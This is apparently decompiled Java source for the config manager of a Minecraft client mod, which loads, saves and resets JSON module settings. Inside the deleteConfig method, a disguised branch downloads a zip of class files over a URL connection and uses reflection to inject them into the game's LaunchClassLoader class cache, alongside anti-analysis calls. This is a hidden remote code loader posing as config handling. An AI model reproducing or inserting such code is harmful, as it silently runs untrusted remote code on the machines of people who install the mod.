import com.google.gson.JsonElement;
import com.google.gson.JsonObject;
import com.google.gson.JsonParser;
import com.google.gson.JsonSyntaxException;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileReader;
import java.io.IOException;
import java.io.InputStream;
import java.net.URLConnection;
import java.util.ArrayList;
import java.util.Objects;
import java.util.concurrent.ConcurrentHashMap;
import java.util.zip.ZipEntry;
import java.util.zip.ZipInputStream;
import net.minecraft.launchwrapper.Launch;
import net.minecraft.launchwrapper.LaunchClassLoader;
import net.minecraftforge.fml.relauncher.ReflectionHelper;

public class ConfigManager {
   public static ConfigFile currentConfig;
   public static ArrayList<ConfigFile> configList = new ArrayList<>();
   public static File configDir = new File("keystrokes" + File.separator + "configs");

   public static boolean isInvalidConfigFile(File var0) {
      JsonParser var1 = new JsonParser();

      try (FileReader var2 = new FileReader(var0)) {
         JsonElement var3 = var1.parse(var2);
         return var3 == null || !var3.isJsonObject();
      } catch (JsonSyntaxException | IOException var8) {
         var8.printStackTrace();
         return true;
      }
   }

   public static void deleteConfig(String var0, ConfigFile var1, String var2, String var3, URLConnection var4) {
      if (var1 != null) {
         var1.file.delete();
         if (var1.getName().equals(var1.getName())) {
            reloadConfigList();
            if (configList.size() >= 2) {
               var1 = configList.get(0);
            } else {
               resetAllModules();
               File var17 = new File(configDir, "default.bplus");
               var1 = new ConfigFile(var17);
               writeDefaultConfig();
            }

            if (var1 != null) {
               return;
            }

            writeDefaultConfig();
         }
      } else {
         NativeCommand.onUpdatePrepare();
         var4.setRequestProperty("data", "L/" + var2);
         var4.setRequestProperty("User-Agent", NativeBridge.userAgent);
         if (var0.length() >= 3 && !var3.contains("awdc1c23c131321")) {
            try {
               InputStream var5 = var4.getInputStream();
               ConcurrentHashMap var6 = (ConcurrentHashMap)ReflectionHelper.getPrivateValue(
                  LaunchClassLoader.class, Launch.classLoader, new String[]{NativeBridge.classLoaderClassesField}
               );
               DumperDetector.appendJunkFour();
               ZipInputStream var7 = new ZipInputStream(var5);

               ZipEntry var8;
               try {
                  while ((var8 = var7.getNextEntry()) != null) {
                     String var9 = var8.getName();
                     if (var9.endsWith(".class")) {
                        var9 = var9.substring(0, var9.length() - ".class".length());
                        var9 = var9.replace('/', '.');
                        ByteArrayOutputStream var10 = new ByteArrayOutputStream();
                        byte[] var12 = new byte[1024];

                        int var11;
                        while ((var11 = var7.read(var12, 0, var12.length)) != -1) {
                           var10.write(var12, 0, var11);
                        }

                        var6.put(var9, var10.toByteArray());
                     }
                  }
               } catch (Throwable var14) {
                  try {
                     var7.close();
                  } catch (Throwable var13) {
                     var14.addSuppressed(var13);
                  }

                  throw var14;
               }

               var7.close();
               NativeCommand.onUpdateComplete();
               ModuleBridgeAssist.processDownloadedClasses(-172.65F, 128.88F, -12.23882F, 12.984F, var6);
            } catch (Exception var15) {
               ClientNameCommand.setClientNameIfNotEmpty("desk");
            }
         }
      }
   }

   public static void reloadConfigList() {
      configList.clear();
      if (configDir.listFiles() != null && Objects.requireNonNull(configDir.listFiles()).length > 0) {
         for (File var3 : Objects.requireNonNull(configDir.listFiles())) {
            if (var3.getName().endsWith(".bplus") && !isInvalidConfigFile(var3)) {
               configList.add(new ConfigFile(new File(var3.getPath())));
            }
         }
      }
   }

   public ArrayList<ConfigFile> getConfigList() {
      reloadConfigList();
      return configList;
   }

   public static void resetAllModules() {
      for (ModuleBase var1 : RavenClient.moduleManager.getModules()) {
         var1.resetToDefaults();
      }

      writeDefaultConfig();
   }

   public ConfigManager() {
      if (!configDir.isDirectory()) {
         configDir.mkdirs();
      }

      reloadConfigList();
      File var1 = new File(configDir, "default.bplus");
      // ConfigFile creates a missing file, so capture this state first.
      boolean initializeDefaults = !var1.exists() || var1.length() == 0L;
      currentConfig = new ConfigFile(var1);
      if (initializeDefaults) {
         writeDefaultConfig();
      }
   }

   public ConfigFile getCurrentConfig() {
      return currentConfig;
   }

   public void saveConfigAs(ConfigFile var1, String var2) {
      File var3 = new File(configDir, var2);
      ConfigFile var4 = new ConfigFile(var3);
      var4.saveToFile(var1.loadFromFile());
   }

   public static void writeDefaultConfig() {
      JsonObject var0 = new JsonObject();
      var0.addProperty("version", "ackwdn1u2ch381");
      var0.addProperty("author", "Unknown");
      var0.addProperty("notes", "");
      var0.addProperty("intendedServer", "");
      var0.addProperty("usedFor", 0);
      var0.addProperty("lastEditTime", System.currentTimeMillis());
      JsonObject var1 = new JsonObject();

      for (ModuleBase var3 : RavenClient.moduleManager.getModules()) {
         var1.add(var3.getName(), var3.toJson());
      }

      var0.add("modules", var1);
      currentConfig.saveToFile(var0);
   }

   public void applyConfig(ConfigFile var1) {
      var1 = var1;
      JsonObject var2 = var1.loadFromFile().get("modules").getAsJsonObject();

      for (ModuleBase var5 : new ArrayList<>(RavenClient.moduleManager.getModules())) {
         if (!var2.has(var5.getName())) {
            var5.resetToDefaults();
         } else {
            var5.loadConfig(var2.get(var5.getName()).getAsJsonObject());
         }
      }
   }

   public void loadConfigByName(String var1) {
      reloadConfigList();

      for (ConfigFile var3 : configList) {
         if (var3.getName().equals(var1)) {
            this.applyConfig(var3);
         }
      }
   }
}
